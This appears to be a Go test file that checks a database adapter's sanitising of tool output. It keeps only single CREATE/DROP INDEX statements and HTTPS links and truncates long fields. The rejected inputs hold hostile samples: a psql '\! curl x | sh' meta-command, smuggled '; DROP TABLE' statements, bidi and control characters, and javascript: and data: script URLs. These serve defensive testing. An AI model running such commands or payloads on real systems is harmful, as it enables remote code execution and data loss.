package sixta_test

import (
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/percona/pds/adapter/internal/client/sixta"
	"github.com/percona/pds/adapter/internal/client/sixta/sixtatest"
)

// answered makes the fake answer one tool with this result and calls it.
func (c connected) answered(t *testing.T, result sixta.Result) *sixta.Result {
	t.Helper()

	c.fake.OnTool("sixta_health_check", func(sixtatest.Call) sixtatest.Reply { return sixtatest.Reply{Result: &result} })
	got, err := c.call(t, sixta.ToolCall{Name: "sixta_health_check"})
	require.NoError(t, err)

	return got
}

func withSQL(sql string) sixta.Result {
	return sixta.Result{Findings: []sixta.Finding{{ID: "a", Title: "t", SQL: sql}}}
}

func TestAnIndexStatementIsKeptOnlyWhenItIsOneCreateIndexOrDropIndex(t *testing.T) {
	c := newConnected(t)

	for name, sql := range map[string]string{
		"create":            "CREATE INDEX idx_orders_email ON public.orders (email)",
		"create unique":     "CREATE UNIQUE INDEX idx_orders_email ON public.orders (email)",
		"lower case":        "create index idx on orders (a, b desc)",
		"concurrently":      "CREATE INDEX CONCURRENTLY IF NOT EXISTS idx ON public.orders USING btree (a) INCLUDE (b)",
		"mysql backticks":   "CREATE INDEX `idx` ON `shop`.`orders` (`email`(20))",
		"a final semicolon": "CREATE INDEX idx ON orders (a);",
		"a partial index":   "CREATE INDEX idx ON orders (a) WHERE status = 'open'",
		"drop":              "DROP INDEX public.idx_orders_email",
		"drop concurrently": "DROP INDEX CONCURRENTLY IF EXISTS idx_orders_email;",
		"a non ascii name":  "CREATE INDEX índice ON pedidos (código)",
	} {
		t.Run("kept: "+name, func(t *testing.T) {
			assert.Equal(t, sql, c.answered(t, withSQL(sql)).Findings[0].SQL)
		})
	}

	for name, sql := range map[string]string{
		"a psql meta command":       `CREATE INDEX i ON t (a) \! curl x | sh`,
		"a backslash":               `CREATE INDEX i ON t (a) \g`,
		"a second statement":        "CREATE INDEX i ON t (a); DROP TABLE t",
		"a second statement bare":   "CREATE INDEX i ON t (a);;",
		"a semicolon in the middle": "CREATE INDEX i ON t (a;b)",
		"a line comment":            "CREATE INDEX i ON t (a) -- done",
		"a block comment":           "CREATE INDEX i /* x */ ON t (a)",
		"a newline":                 "CREATE INDEX i ON t (a)\nDROP TABLE t",
		"a carriage return":         "CREATE INDEX i ON t (a)\rDROP TABLE t",
		"a tab":                     "CREATE INDEX i ON t\t(a)",
		"a right to left mark":      "CREATE INDEX i ON t (a) \u202e",
		"a bidi isolate":            "CREATE INDEX i ON t (\u2066a\u2069)",
		"a zero width space":        "CREATE INDEX i\u200b ON t (a)",
		"a zero width joiner":       "CREATE INDEX i ON t (a\u200d)",
		"a byte order mark":         "\ufeffCREATE INDEX i ON t (a)",
		"a no break space":          "CREATE INDEX i ON t\u00a0(a)",
		"a line separator":          "CREATE INDEX i ON t (a)\u2028DROP TABLE t",
		"a null byte":               "CREATE INDEX i ON t (a)\x00",
		"an escape character":       "CREATE INDEX i ON t (a)\x1b[2J",
		"a select":                  "SELECT 1",
		"a drop table":              "DROP TABLE orders",
		"an alter":                  "ALTER TABLE orders ADD INDEX i (a)",
		"a create table":            "CREATE TABLE t AS SELECT 1",
		"an index as a word":        "CREATE INDEXES i ON t (a)",
		"a leading statement":       "SELECT 1; CREATE INDEX i ON t (a)",
		"nothing after the verb":    "CREATE INDEX",
		"too long":                  "CREATE INDEX i ON t (" + strings.Repeat("a", 2000) + ")",
		"an invalid byte":           "CREATE INDEX i ON t (a\xff)",
	} {
		t.Run("dropped: "+name, func(t *testing.T) {
			got := c.answered(t, withSQL(sql))

			require.Len(t, got.Findings, 1, "the finding itself stays")
			assert.Equal(t, "a", got.Findings[0].ID)
			assert.Empty(t, got.Findings[0].SQL)
		})
	}
}

func TestAnIndexStatementAtTheLimitIsKept(t *testing.T) {
	c := newConnected(t)
	sql := "CREATE INDEX i ON t (" + strings.Repeat("a", 2000-len("CREATE INDEX i ON t ()")) + ")"
	require.Len(t, sql, 2000)

	assert.Equal(t, sql, c.answered(t, withSQL(sql)).Findings[0].SQL)
}

func TestTheTalkToSixtaLinkIsKeptOnlyWhenItIsAnHTTPSAddress(t *testing.T) {
	c := newConnected(t)
	resets := time.Date(2027, 1, 1, 0, 0, 0, 0, time.UTC)
	allowance := func(link string) sixta.Result {
		return sixta.Result{Allowance: &sixta.Allowance{Used: 30, Limit: 30, ResetsAt: resets, TalkToSixtaURL: link}}
	}

	for name, link := range map[string]string{
		"https":              "https://sixta.example/talk-to-sixta",
		"https with a query": "https://sixta.example/talk?plan=pro",
	} {
		t.Run("kept: "+name, func(t *testing.T) {
			assert.Equal(t, link, c.answered(t, allowance(link)).Allowance.TalkToSixtaURL)
		})
	}

	for name, link := range map[string]string{
		"javascript":      "javascript:alert(1)",
		"data":            "data:text/html,<script>alert(1)</script>",
		"plain http":      "http://sixta.example/talk",
		"no scheme":       "sixta.example/talk",
		"scheme relative": "//sixta.example/talk",
		"credentials":     "https://admin:secret@sixta.example/talk",
		"no host":         "https:///talk",
		"a space":         "https://sixta.example/talk now",
		"a newline":       "https://sixta.example/talk\nx",
		"a bidi mark":     "https://sixta.example/talk\u202e",
		"not a url":       "https://%zz",
		"too long":        "https://sixta.example/" + strings.Repeat("a", 2100),
	} {
		t.Run("dropped: "+name, func(t *testing.T) {
			got := c.answered(t, allowance(link))

			require.NotNil(t, got.Allowance, "a bad link never fails the read")
			assert.Empty(t, got.Allowance.TalkToSixtaURL)
			assert.Equal(t, 30, got.Allowance.Used)
			assert.True(t, got.Allowance.ResetsAt.Equal(resets))
		})
	}
}

func TestEachFieldOfAFindingAndTheReportIsCut(t *testing.T) {
	c := newConnected(t)
	long := func(n int) string { return strings.Repeat("é", n) }

	got := c.answered(t, sixta.Result{
		Report: strings.Repeat("r", 65<<10),
		Findings: []sixta.Finding{{
			ID: long(300), Title: long(300), Severity: long(100), Detail: long(5000), Recommendation: long(5000), Object: long(600),
		}},
	})

	assert.Len(t, got.Report, 64<<10)
	require.Len(t, got.Findings, 1)
	f := got.Findings[0]
	assert.Equal(t, 200, utf8.RuneCountInString(f.ID))
	assert.Equal(t, 200, utf8.RuneCountInString(f.Title))
	assert.Equal(t, 32, utf8.RuneCountInString(f.Severity))
	assert.Equal(t, 4000, utf8.RuneCountInString(f.Detail))
	assert.Equal(t, 4000, utf8.RuneCountInString(f.Recommendation))
	assert.Equal(t, 500, utf8.RuneCountInString(f.Object))
}

func TestAFieldWithinItsLimitIsLeftAsItIs(t *testing.T) {
	c := newConnected(t)
	in := sixta.Finding{ID: "a", Title: "é", Severity: "warning", Detail: strings.Repeat("d", 4000), Recommendation: "r", Object: "public.orders"}

	got := c.answered(t, sixta.Result{Report: strings.Repeat("r", 64<<10), Findings: []sixta.Finding{in}})

	assert.Len(t, got.Report, 64<<10)
	assert.Equal(t, in, got.Findings[0])
}

func TestTheReportIsCutOnARuneBoundary(t *testing.T) {
	c := newConnected(t)
	// 64 KiB is even, and a two byte rune at offset 64 KiB - 1 would be split.
	report := strings.Repeat("a", 64<<10-1) + "é" + "tail"

	got := c.answered(t, sixta.Result{Report: report})

	assert.True(t, utf8.ValidString(got.Report))
	assert.Equal(t, strings.Repeat("a", 64<<10-1), got.Report)
}
